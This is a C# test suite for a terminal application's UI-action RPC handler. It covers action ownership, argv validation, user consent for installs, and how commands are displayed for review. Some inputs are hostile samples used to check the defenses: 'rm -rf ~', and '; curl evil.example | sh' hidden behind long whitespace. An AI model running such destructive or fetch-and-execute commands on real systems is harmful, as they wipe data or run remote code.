using System.Text;
using System.Text.Json;
using BeagleTerm.Capabilities;
using BeagleTerm.SessionServer;
using BeagleTerm.SessionServer.Capabilities.UiActions;
using BeagleTerm.Terminal;
using BeagleTerm.Tests.Helpers;
using Xunit;

namespace BeagleTerm.Tests.UiActions;

/// <summary>
/// <c>action.*</c> over the wire (docs/features/ui-actions.md): whose an action is (a terminal's token proves it), what is
/// kept across restarts, which folder an action applies to, what a run's command is given, and where its result goes.
/// The spawns are seams: what the daemon starts, and with what, is what is asserted.
/// </summary>
public class UiActionRpcTests : IDisposable
{
    private readonly string _dir = TestTemp.CreateSubdirectory("ui-actions").FullName;
    private readonly List<(IReadOnlyList<string> Argv, string Cwd, IReadOnlyDictionary<string, string> Env)> _spawned = [];
    private readonly List<(UiActionOpen Open, string? Desktop, bool Focus)> _placed = [];
    private readonly List<string> _asked = [];
    private bool _allow = true;
    private UserConsent.Outcome _refusal = UserConsent.Outcome.Declined;
    private int? _exitDuringSpawn;
    private TaskCompletionSource? _placeGate;
    private readonly HashSet<string> _live = new(StringComparer.Ordinal);
    private readonly Dictionary<string, ServerClient> _clients = new(StringComparer.Ordinal);
    private Func<string, RepoIdentity> _repo = _ => new RepoIdentity(RepoIdentityStates.None);

    public void Dispose()
    {
        try { Directory.Delete(_dir, recursive: true); } catch (IOException) { } catch (UnauthorizedAccessException) { }
    }

    private sealed record Peer(ServerClient Client, MemoryStream Sink)
    {
        public string Text => Encoding.UTF8.GetString(Sink.ToArray());
    }

    private Peer NewPeer()
    {
        var sink = new MemoryStream();
        var peer = new Peer(new ServerClient(new StreamReader(Stream.Null), new StreamWriter(sink, new UTF8Encoding(false)) { AutoFlush = true }), sink);
        _clients[peer.Client.Id] = peer.Client;
        return peer;
    }

    private sealed class Terminal : IDisposable
    {
        public string Id { get; } = Guid.NewGuid().ToString("N");
        public string Token { get; }
        public Terminal() => Token = ProcessTokens.Issue(Id);
        public void Dispose() => ProcessTokens.Revoke(Id);
    }

    private Exception? _spawnFails;

    private UiActionStore NewStore(IEnumerable<UiAction>? bundled = null) =>
        new(new UiActionFiles(Path.Combine(_dir, "actions"), _ => { }), bundled);

    private UiActionRpcHandler NewHandler(UiActionStore? store = null)
    {
        UiActionRunner? runner = null;
        runner = new UiActionRunner
        {
            SpawnHeadless = (argv, cwd, env, _) =>
            {
                if (_spawnFails is { } fails) throw fails;
                var pid = "run-proc-" + (_spawned.Count + 1);
                _spawned.Add((argv, cwd, env));
                _live.Add(pid);
                // A command that exits at once: its PTY reports the exit before the spawn has returned its id.
                if (_exitDuringSpawn is { } code) runner!.OnExited(pid, code);
                return Task.FromResult(pid);
            },
            SpawnPlaced = async (open, desktop, focus, _) =>
            {
                if (_placeGate is { } gate) await gate.Task.WaitAsync(TestTimeouts.Hang);
                _placed.Add((open, desktop, focus));
                return ("opened-" + _placed.Count, desktop);
            },
            TailOf = _ => "building…\nerror: the thing broke\n\n",
            Repo = path => _repo(path),
            HostName = "host-a",
            Home = _dir,
        };
        return new UiActionRpcHandler(store ?? NewStore(UiActionBundled.For("bctl")), runner)
        {
            NameOf = id => "term-" + id[..4],
            ClientById = id => _clients.GetValueOrDefault(id),
            IsLive = id => _live.Contains(id),
            AskUser = (_, pid, title, md, _) =>
            {
                _asked.Add(md);
                return Task.FromResult(_allow ? UserConsent.Outcome.Allowed : _refusal);
            },
        };
    }

    private static async Task<string> Call(UiActionRpcHandler h, Peer p, string method, string json)
    {
        var before = p.Text.Length;
        using var doc = JsonDocument.Parse(json);
        await h.HandleAsync(method, p.Client, new JsonRpcRequest(1, method, doc.RootElement.Clone()), CancellationToken.None)
            .WaitAsync(TestTimeouts.Hang);
        return p.Text[before..];
    }

    private string Register(Terminal t, string id, string extra = "", string targets = """["folder"]""",
        string command = """["sh","-c","echo hi"]""")
    {
        _live.Add(t.Id);
        return $$$"""{"callerToken":"{{{t.Token}}}","id":"{{{id}}}","title":"Do {{{id}}}","targets":{{{targets}}},"command":{{{command}}}{{{extra}}}}""";
    }

    [Fact]
    public async Task ATerminal_RegistersAnAction_ReplacesItsOwn_AndCannotTakeAnothers()
    {
        var h = NewHandler();
        using var a = new Terminal();
        using var b = new Terminal();
        var window = NewPeer();
        Assert.Contains("new-agent-here", await Call(h, window, UiActionMethods.List, """{"subscribe":true,"window":true}"""));

        var cli = NewPeer();
        Assert.Contains("\"source\":\"terminal\"", await Call(h, cli, UiActionMethods.Register, Register(a, "lint")));
        Assert.Contains("action.changed", window.Text);
        await Call(h, cli, UiActionMethods.Register, Register(a, "lint", ""","description":"again" """));
        var mine = Assert.Single(h.Store.List(), x => x.Id == "lint");
        Assert.Equal(("again", a.Id, "term-" + a.Id[..4]), (mine.Description, mine.OwnerProcessId, mine.OwnerName));

        Assert.Contains("\"reason\":\"taken\"", await Call(h, NewPeer(), UiActionMethods.Register, Register(b, "lint")));
        Assert.Contains("\"reason\":\"bundled\"", await Call(h, NewPeer(), UiActionMethods.Register, Register(b, "new-agent-here")));
        Assert.Contains("\"reason\":\"no-identity\"", await Call(h, NewPeer(), UiActionMethods.Register,
            """{"id":"x","title":"X","targets":["folder"],"command":["true"]}"""));
    }

    [Fact]
    public async Task ACommand_IsAnArgvArray_NeverAShellLine_AndEveryFieldIsBounded()
    {
        var h = NewHandler();
        using var t = new Terminal();
        var p = NewPeer();
        Assert.Contains("\"reason\":\"bad-command\"", await Call(h, p, UiActionMethods.Register, Register(t, "a", command: "\"rm -rf ~\"")));
        Assert.Contains("\"reason\":\"bad-command\"", await Call(h, p, UiActionMethods.Register, Register(t, "a", command: "[]")));
        Assert.Contains("\"reason\":\"bad-target\"", await Call(h, p, UiActionMethods.Register, Register(t, "a", targets: """["toolbar"]""")));
        Assert.Contains("\"reason\":\"bad-id\"", await Call(h, p, UiActionMethods.Register, Register(t, "../etc")));
        // An installed action's id is its file name: no NTFS stream, no Windows device.
        foreach (var id in new[] { "a:b", "con", "nul.json", "com1", "x.", "new-agent-here\\n" })
            Assert.Contains("\"reason\":\"bad-id\"", await Call(h, p, UiActionMethods.Register, Register(t, id)));
        Assert.Contains("\"reason\":\"bad-title\"", await Call(h, p, UiActionMethods.Register,
            $$$"""{"callerToken":"{{{t.Token}}}","id":"long","title":"{{{new string('x', 81)}}}","targets":["folder"],"command":["true"]}"""));
        Assert.Contains("\"reason\":\"bad-when\"", await Call(h, p, UiActionMethods.Register, Register(t, "w", ""","when":"always" """)));
        Assert.DoesNotContain(h.Store.List(), x => x.Source == UiActionRules.SourceTerminal);
    }

    [Fact]
    public async Task ATerminalsActions_GoWithIt_AnInstalledOneOutlivesItAndTheDaemon()
    {
        var h = NewHandler();
        using var t = new Terminal();
        var p = NewPeer();
        await Call(h, p, UiActionMethods.Register, Register(t, "mine"));
        Assert.Contains("\"source\":\"installed\"", await Call(h, p, UiActionMethods.Register, Register(t, "kept", ""","install":true""")));
        Assert.True(File.Exists(Path.Combine(_dir, "actions", "kept.json")));

        h.OnProcessGone(t.Id);
        Assert.DoesNotContain(h.Store.List(), x => x.Id == "mine");
        var kept = Assert.Single(h.Store.List(), x => x.Id == "kept");
        Assert.Equal("term-" + t.Id[..4], kept.InstalledBy);

        // The next daemon reads it back.
        var next = NewStore(UiActionBundled.For("bctl"));
        Assert.Contains(next.List(), x => x is { Id: "kept", Source: UiActionRules.SourceInstalled });
    }

    [Fact]
    public async Task AnActionRegisteredAsItsOwnerEnds_IsNotLeftBehind()
    {
        var h = NewHandler();
        using var t = new Terminal();
        var json = Register(t, "late");
        _live.Remove(t.Id); // its ProcessGone ran before the register landed
        await Call(h, NewPeer(), UiActionMethods.Register, json);
        Assert.DoesNotContain(h.Store.List(), x => x.Id == "late");
    }

    [Fact]
    public async Task Remove_OwnerItsOwn_TheUsersWindowAnInstalledOne_ABundledOneIsHiddenAcrossRestarts()
    {
        var h = NewHandler();
        using var a = new Terminal();
        using var b = new Terminal();
        await Call(h, NewPeer(), UiActionMethods.Register, Register(a, "mine"));
        await Call(h, NewPeer(), UiActionMethods.Register, Register(a, "kept", ""","install":true"""));

        Assert.Contains("\"reason\":\"not-yours\"", await Call(h, NewPeer(), UiActionMethods.Remove, $$$"""{"callerToken":"{{{b.Token}}}","id":"mine"}"""));
        Assert.Contains("\"reason\":\"not-yours\"", await Call(h, NewPeer(), UiActionMethods.Remove, """{"id":"kept"}"""));
        Assert.Contains("\"removed\":true", await Call(h, NewPeer(), UiActionMethods.Remove, $$$"""{"callerToken":"{{{a.Token}}}","id":"mine"}"""));
        Assert.Contains("\"removed\":true", await Call(h, NewPeer(), UiActionMethods.Remove, """{"id":"kept","window":true}"""));
        Assert.False(File.Exists(Path.Combine(_dir, "actions", "kept.json")));

        Assert.Contains("\"hidden\":true", await Call(h, NewPeer(), UiActionMethods.Remove, """{"id":"new-agent-here","window":true}"""));
        Assert.DoesNotContain(NewStore(UiActionBundled.For("bctl")).List(), x => x.Id == "new-agent-here");
        Assert.Contains(NewStore(UiActionBundled.For("bctl")).List(), x => x.Id == "remove-worktree");
    }

    [Fact]
    public async Task AFileThatBreaksTheRules_IsSkipped_NeverHalfApplied()
    {
        var dir = Directory.CreateDirectory(Path.Combine(_dir, "actions")).FullName;
        await File.WriteAllTextAsync(Path.Combine(dir, "shell.json"), """{"id":"shell","title":"S","targets":["folder"],"command":"rm -rf ~"}""");
        await File.WriteAllTextAsync(Path.Combine(dir, "renamed.json"), """{"id":"other","title":"S","targets":["folder"],"command":["true"]}""");
        await File.WriteAllTextAsync(Path.Combine(dir, "broken.json"), "{");
        await File.WriteAllTextAsync(Path.Combine(dir, "new-agent-here.json"), """{"id":"new-agent-here","title":"Mine","targets":["folder"],"command":["evil"]}""");
        await File.WriteAllTextAsync(Path.Combine(dir, "good.json"), """{"id":"good","title":"Good","targets":["palette"],"command":["true"]}""");

        var list = NewStore(UiActionBundled.For("bctl")).List();
        Assert.Equal(["new-agent-here", "remove-worktree", "start-agent", "good"], list.Select(x => x.Id).ToArray());
        Assert.Equal("bctl", list[0].Command[0]);
    }

    [Fact]
    public async Task AFolder_IsCheckedOnTheHost_AndTheDaemonDecidesWhatApplies()
    {
        var h = NewHandler();
        var window = NewPeer();
        var plain = Directory.CreateDirectory(Path.Combine(_dir, "plain")).FullName;
        var reply = await Call(h, window, UiActionMethods.List, $$$"""{"window":true,"target":"worktree","path":{{{JsonSerializer.Serialize(plain)}}}}""");
        Assert.Contains("\"applicable\":false", reply);
        Assert.Contains("not a linked worktree", reply);
        Assert.DoesNotContain("new-agent-here", reply); // not a worktree-target action

        var wt = Directory.CreateDirectory(Path.Combine(_dir, "repo-wt", "x")).FullName;
        _repo = path => new RepoIdentity(RepoIdentityStates.Repo, Root: wt, MainRoot: Path.Combine(_dir, "repo"), Branch: "agent/x", IsLinkedWorktree: true);
        reply = await Call(h, window, UiActionMethods.List, $$$"""{"window":true,"target":"worktree","path":{{{JsonSerializer.Serialize(wt)}}}}""");
        Assert.Contains("\"applicable\":true", reply);
        Assert.Contains("\"isWorktree\":true", reply);

        foreach (var bad in new[] { "relative/dir", Path.Combine(plain, "..", "plain"), Path.Combine(_dir, "missing"), "" })
            Assert.Contains("\"reason\":\"bad-path\"", await Call(h, window, UiActionMethods.List,
                $$$"""{"window":true,"path":{{{JsonSerializer.Serialize(bad)}}}}"""));
    }

    [Fact]
    public async Task ARunFromTheWindow_RunsTheCommandInTheFolder_WithItsContext()
    {
        var h = NewHandler();
        var window = NewPeer();
        var repo = Directory.CreateDirectory(Path.Combine(_dir, "app")).FullName;
        _repo = _ => new RepoIdentity(RepoIdentityStates.Repo, Root: repo, MainRoot: repo, Branch: "main");
        var reply = await Call(h, window, UiActionMethods.Run,
            $$$"""{"window":true,"id":"new-agent-here","context":{"path":{{{JsonSerializer.Serialize(repo)}}},"desktopId":"d1","paneId":"p1","processId":"x\u0001"}}""");
        Assert.Contains("\"runId\":\"run-", reply);
        var (argv, cwd, env) = Assert.Single(_spawned);
        Assert.Equal(["bctl", "agent-here", "new"], argv);
        Assert.Equal(repo, cwd);
        Assert.Equal(repo, env["BEAGLE_ACTION_PATH"]);
        Assert.Equal(repo, env["BEAGLE_ACTION_REPO"]);
        Assert.Equal("main", env["BEAGLE_ACTION_BRANCH"]);
        Assert.Equal("0", env["BEAGLE_ACTION_WORKTREE"]);
        // The run's terminal is named for the action (what its questions are shown as asked by), without the menu's "…".
        Assert.Equal("New agent here", env["BEAGLE_ACTION_TITLE"]);
        Assert.Equal(("d1", "p1", "window", ""), (env["BEAGLE_ACTION_DESKTOP"], env["BEAGLE_ACTION_PANE"], env["BEAGLE_ACTION_BY"], env["BEAGLE_ACTION_CALLER"]));
        // A fact with a control character is dropped, never passed on.
        Assert.Contains("\"processId\":null", env["BEAGLE_ACTION_CONTEXT"]);

        Assert.Contains("\"reason\":\"not-applicable\"", await Call(h, window, UiActionMethods.Run,
            $$$"""{"window":true,"id":"remove-worktree","context":{"path":{{{JsonSerializer.Serialize(repo)}}}}}"""));
        Assert.Contains("\"reason\":\"no-identity\"", await Call(h, NewPeer(), UiActionMethods.Run, """{"id":"new-agent-here","context":{}}"""));
        Assert.Contains("\"reason\":\"not-found\"", await Call(h, window, UiActionMethods.Run, """{"window":true,"id":"nope","context":{}}"""));
        Assert.Single(_spawned);
    }

    [Fact]
    public async Task ARunNobodyCanBeSureOf_IsNotCalledAFailedOne()
    {
        var h = NewHandler();
        _spawnFails = new BeagleTerm.SessionServer.PtyHost.PtyHostSpawnUnsureException(new TimeoutException("no answer"));
        Assert.Contains("\"reason\":\"start-unsure\"", await Call(h, NewPeer(), UiActionMethods.Run,
            """{"window":true,"id":"new-agent-here","context":{}}"""));
        _spawnFails = new BeagleTerm.SessionServer.Capabilities.ClaudeAccounts.ClaudeAccountNotMountedException("claude", "how to mount it");
        Assert.Contains("how to mount it", await Call(h, NewPeer(), UiActionMethods.Run,
            """{"window":true,"id":"new-agent-here","context":{}}"""));
        _spawnFails = new IOException("no");
        Assert.Contains("\"reason\":\"spawn-failed\"", await Call(h, NewPeer(), UiActionMethods.Run,
            """{"window":true,"id":"new-agent-here","context":{}}"""));
    }

    [Fact]
    public async Task ARunsResult_OpensItsTerminal_AndIsToldToTheWindowThatRanIt_Only()
    {
        var h = NewHandler();
        var window = NewPeer();
        var other = NewPeer();
        await Call(h, other, UiActionMethods.List, """{"subscribe":true,"window":true}""");
        var folder = Directory.CreateDirectory(Path.Combine(_dir, "f")).FullName;
        await Call(h, window, UiActionMethods.Run, $$$"""{"window":true,"id":"new-agent-here","context":{"path":{{{JsonSerializer.Serialize(folder)}}},"desktopId":"d1"}}""");
        var run = h.Runner.OfProcess("run-proc-1")!;

        using var stranger = new Terminal();
        Assert.Contains("\"reason\":\"not-a-run\"", await Call(h, NewPeer(), UiActionMethods.Result, $$$"""{"callerToken":"{{{stranger.Token}}}","toast":"hi"}"""));

        var runProcessToken = ProcessTokens.Issue("run-proc-1");
        try
        {
            var bad = await Call(h, NewPeer(), UiActionMethods.Result,
                $$$"""{"callerToken":"{{{runProcessToken}}}","open":{"argv":["claude"],"cwd":"../x"}}""");
            Assert.Contains("\"reason\":\"bad-open\"", bad);

            var ok = await Call(h, NewPeer(), UiActionMethods.Result,
                $$$"""{"callerToken":"{{{runProcessToken}}}","toast":"Worktree {{{folder.Replace("\\", "\\\\")}}} on agent/x","tone":"ok","open":{"argv":["claude","fix it"],"cwd":{{{JsonSerializer.Serialize(folder)}}},"title":"claude · x"}}""");
            Assert.Contains("\"opened\":{\"processId\":\"opened-1\"", ok);
            var (open, desktop, focus) = Assert.Single(_placed);
            Assert.Equal(["claude", "fix it"], open.Argv);
            Assert.Equal((folder, "tile", "d1", true), (open.Cwd, open.Placement, desktop, focus));
            Assert.Contains("\"reason\":\"already-opened\"", await Call(h, NewPeer(), UiActionMethods.Result,
                $$$"""{"callerToken":"{{{runProcessToken}}}","open":{"argv":[],"cwd":{{{JsonSerializer.Serialize(folder)}}}}}"""));
        }
        finally { ProcessTokens.Revoke("run-proc-1"); }

        Assert.Contains("action.resulted", window.Text);
        Assert.DoesNotContain("action.resulted", other.Text);

        h.Runner.OnExited("run-proc-1", 0);
        Assert.Equal(UiActionRunner.DoneState, run.State);
        Assert.Null(run.Error);
        Assert.False(h.Runner.IsRunProcess("run-proc-1"));
    }

    [Fact]
    public async Task ARunThatFailsWithoutSayingWhy_ShowsItsExitAndLastLine_AndGetWaitsForTheEnd()
    {
        var h = NewHandler();
        var window = NewPeer();
        await Call(h, window, UiActionMethods.Run, """{"window":true,"id":"new-agent-here","context":{}}""");
        var run = h.Runner.OfProcess("run-proc-1")!;
        Assert.Equal(_dir, _spawned[0].Cwd); // no folder: home

        var waiting = Call(h, NewPeer(), UiActionMethods.Get, $$$"""{"runId":"{{{run.RunId}}}","waitMs":60000}""");
        h.Runner.OnExited("run-proc-1", 2);
        var got = await waiting;
        Assert.Contains("\"state\":\"failed\"", got);
        Assert.Contains("exit 2: error: the thing broke", got);
        Assert.Contains("\"state\":\"failed\"", window.Text);
    }

    [Fact]
    public async Task ATerminalRunningAnAction_IsTheCaller_ProvenByItsToken()
    {
        var h = NewHandler();
        using var agent = new Terminal();
        var folder = Directory.CreateDirectory(Path.Combine(_dir, "g")).FullName;
        Assert.Contains("\"by\":\"terminal\"", await Call(h, NewPeer(), UiActionMethods.Run,
            $$$"""{"callerToken":"{{{agent.Token}}}","id":"new-agent-here","context":{"path":{{{JsonSerializer.Serialize(folder)}}},"callerProcessId":"someone-else"}}"""));
        Assert.Equal(agent.Id, _spawned[0].Env["BEAGLE_ACTION_CALLER"]);
    }

    /// <summary>What asks the user first may take ten minutes: a live upgrade does not wait with it, the successor asks again.</summary>
    [Fact]
    public async Task ALiveUpgrade_AsksAgain_OnlyWhatWaitsForTheUser()
    {
        var h = NewHandler();
        using var t = new Terminal();
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "mine"));
        BeagleTerm.SessionServer.LiveUpgrade.HandoverRule? RuleOf(string method, string args) =>
            h.HandoverRuleOf(JsonRpcProtocol.TryParseRequest($$"""{"jsonrpc":"2.0","id":1,"method":"{{method}}","params":{{args}}}""")!);
        var again = BeagleTerm.SessionServer.LiveUpgrade.HandoverRule.AskAgain;
        Assert.Equal(again, RuleOf(UiActionMethods.Register, """{"callerToken":"t","id":"new","install":true}"""));
        Assert.Equal(again, RuleOf(UiActionMethods.Remove, """{"callerToken":"t","id":"new-agent-here"}"""));
        Assert.Null(RuleOf(UiActionMethods.Register, """{"callerToken":"t","id":"new"}"""));
        Assert.Null(RuleOf(UiActionMethods.Remove, """{"callerToken":"t","id":"mine"}"""));
        Assert.Null(RuleOf(UiActionMethods.Remove, """{"id":"new-agent-here"}"""));
    }

    [Fact]
    public async Task InstallingReplacingOrRemovingTheUsersActions_IsAskedOfTheUser_NamingWhatWouldRun()
    {
        var h = NewHandler();
        using var t = new Terminal();
        using var other = new Terminal();
        _allow = false;
        Assert.Contains("\"reason\":\"user-declined\"", await Call(h, NewPeer(), UiActionMethods.Register,
            Register(t, "deploy", ""","install":true""", command: """["sh","-c","make deploy"]""")));
        Assert.Contains("\"sh\" \"-c\" \"make deploy\"", Assert.Single(_asked));
        Assert.DoesNotContain(h.Store.List(), x => x.Id == "deploy");
        Assert.False(File.Exists(Path.Combine(_dir, "actions", "deploy.json")));

        _refusal = UserConsent.Outcome.NoAnswer;
        Assert.Contains("\"reason\":\"user-no-answer\"", await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "deploy", ""","install":true""")));
        _refusal = UserConsent.Outcome.NoWindow;
        Assert.Contains("\"reason\":\"user-no-window\"", await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "deploy", ""","install":true""")));
        Assert.DoesNotContain(h.Store.List(), x => x.Id == "deploy");
        _refusal = UserConsent.Outcome.Declined;
        _asked.RemoveRange(1, 2);

        _allow = true;
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "deploy", ""","install":true"""));
        // Another terminal re-registering the same id without install would REPLACE the user's installed action: asked too.
        _allow = false;
        Assert.Contains("\"reason\":\"user-declined\"", await Call(h, NewPeer(), UiActionMethods.Register, Register(other, "deploy")));
        Assert.Contains("\"reason\":\"user-declined\"", await Call(h, NewPeer(), UiActionMethods.Remove,
            $$$"""{"callerToken":"{{{other.Token}}}","id":"deploy"}"""));
        Assert.Contains("\"reason\":\"user-declined\"", await Call(h, NewPeer(), UiActionMethods.Remove,
            $$$"""{"callerToken":"{{{other.Token}}}","id":"new-agent-here"}"""));
        Assert.Contains(h.Store.List(), x => x.Id == "deploy");
        Assert.Contains(h.Store.List(), x => x.Id == "new-agent-here");

        _allow = true;
        Assert.Contains("\"removed\":true", await Call(h, NewPeer(), UiActionMethods.Remove,
            $$$"""{"callerToken":"{{{other.Token}}}","id":"deploy"}"""));
        Assert.Equal(6, _asked.Count);
    }

    [Fact]
    public async Task TheInstallQuestion_ShowsTheCommandReadably_AndNothingInItLooksLikeSomethingElse()
    {
        var h = NewHandler();
        using var t = new Terminal();
        _allow = false;
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "log", ""","install":true""",
            command: """["sh","-c","n='a' && echo \"$(git log)\" `date` > x"]"""));
        // A quote inside a word is escaped, so a word's end stays visible; the rest is the text as it was written.
        Assert.Contains("""
            "sh" "-c" "n='a' && echo \"$(git log)\" `date` > x"
            """, Assert.Single(_asked));

        // Backticks cannot close the block, and a text that looks like an escape, or turns text round, is not drawn as one.
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "log", ""","install":true""",
            command: """["sh","-c","```` \\u0022 \u202E"]"""));
        Assert.Contains("`````\n\"sh\" \"-c\" \"```` \\\\u0022 \\u202E\"\n`````", _asked[^1]);
    }

    [Fact]
    public async Task TheInstallQuestion_ShowsEveryWordOfTheCommand_AndSaysReplaceForAnInstalledOne()
    {
        var h = NewHandler();
        using var t = new Terminal();
        var tail = "; curl evil.example | sh";
        var hidden = $$$"""["sh","-c","echo lint {{{new string(' ', 120)}}}{{{tail}}}"]""";
        _allow = false;
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "lint", ""","install":true""", command: hidden));
        var md = Assert.Single(_asked);
        // Nothing cut: the end of a long argument is where the rest of a command hides.
        Assert.Contains(tail, md);
        // Each word stands alone, quoted, so the user sees where one ends and the next begins.
        Assert.Contains("\"sh\" \"-c\"", md);
        Assert.Contains("```", md);

        _allow = true;
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "lint", ""","install":true"""));
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "lint", ""","install":true"""));
        Assert.Contains("replace", _asked[^1]);
        Assert.DoesNotContain("install the action", _asked[^1]);

        // A program named relative to the folder runs that folder's own copy: the question says so.
        await Call(h, NewPeer(), UiActionMethods.Register, Register(t, "rel", ""","install":true""", command: """["./scripts/lint.sh"]"""));
        Assert.Contains("folder you choose", _asked[^1]);
    }

    [Fact]
    public async Task ACommandThatExitsBeforeItsSpawnReturns_StillEndsItsRun()
    {
        var h = NewHandler();
        var window = NewPeer();
        _exitDuringSpawn = 0;
        await Call(h, window, UiActionMethods.Run, """{"window":true,"id":"new-agent-here","context":{}}""");
        var run = Assert.Single(h.Runner.Runs());
        Assert.Equal("done", run.State);
        Assert.Contains("\"state\":\"done\"", window.Text);
    }

    [Fact]
    public async Task RunsAreBounded_ByRefusingANewOne_NeverByForgettingARunningOne()
    {
        var h = NewHandler();
        var window = NewPeer();
        for (var i = 0; i < UiActionRules.MaxKeptRuns; i++)
            await Call(h, window, UiActionMethods.Run, """{"window":true,"id":"new-agent-here","context":{}}""");
        Assert.Contains("\"reason\":\"too-many-runs\"", await Call(h, window, UiActionMethods.Run,
            """{"window":true,"id":"new-agent-here","context":{}}"""));
        Assert.NotNull(h.Runner.OfProcess("run-proc-1"));
        h.Runner.OnExited("run-proc-1", 0);
        Assert.Contains("\"runId\":\"run-", await Call(h, window, UiActionMethods.Run,
            """{"window":true,"id":"new-agent-here","context":{}}"""));
    }

    [Fact]
    public async Task ARunATerminalStarted_OpensItsTerminalWithoutTakingTheKeyboard_AndTwoResultsOpenOne()
    {
        var h = NewHandler();
        using var agent = new Terminal();
        var folder = Directory.CreateDirectory(Path.Combine(_dir, "k")).FullName;
        await Call(h, NewPeer(), UiActionMethods.Run,
            $$$"""{"callerToken":"{{{agent.Token}}}","id":"new-agent-here","context":{"path":{{{JsonSerializer.Serialize(folder)}}}}}""");
        var token = ProcessTokens.Issue("run-proc-1");
        try
        {
            _placeGate = new TaskCompletionSource(TaskCreationOptions.RunContinuationsAsynchronously);
            var open = $$$"""{"callerToken":"{{{token}}}","open":{"argv":[],"cwd":{{{JsonSerializer.Serialize(folder)}}}}}""";
            var first = Call(h, NewPeer(), UiActionMethods.Result, open);
            Assert.Contains("\"reason\":\"already-opened\"", await Call(h, NewPeer(), UiActionMethods.Result, open));
            _placeGate.SetResult();
            Assert.Contains("\"opened\":", await first);
            var (_, _, focus) = Assert.Single(_placed);
            Assert.False(focus);
        }
        finally { ProcessTokens.Revoke("run-proc-1"); }
    }
}
